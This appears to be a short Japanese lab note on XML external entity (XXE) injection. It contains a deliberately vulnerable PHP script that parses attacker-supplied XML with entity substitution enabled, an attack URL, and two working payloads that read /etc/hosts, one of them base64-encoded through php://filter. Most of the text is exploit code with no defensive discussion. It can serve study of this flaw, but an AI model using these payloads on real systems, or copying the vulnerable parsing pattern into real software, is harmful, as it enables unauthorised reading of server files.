## XXE-01

特定の要素が画面に表示されるXXE

## 脆弱なソースコード (PHP)

```
<?php
//userリストの読み込み
if (!empty($_GET['url'])) {
    $users = new SimpleXMLElement(file_get_contents($_GET['url']), LIBXML_NOENT);
    foreach ($users->xpath('//name') as $name) {//nameの内容
        echo $name. PHP_EOL;
    }
}
else {
    highlight_file(__FILE__);
}
```

## 攻撃方法

`xxe-02.php?url=http://192.168.5.33/hack/test.xml`

### XMLファイルの中身

```
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE foo [
<!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "file:///etc/hosts" >]>
<root>
<user>
<id>1</id>
<name>&xxe;</name>
</user>
<user>
<id>2</id>
<name>user2</name>
</user>
<user>
<id>2</id>
<name>user3</name>
</user>
</root>
```

### base64エンコードして1行で出す

```
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE foo [
<!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/hosts" >]>
<root>
<user>
<id>1</id>
<name>&xxe;</name>
</user>
</root>
```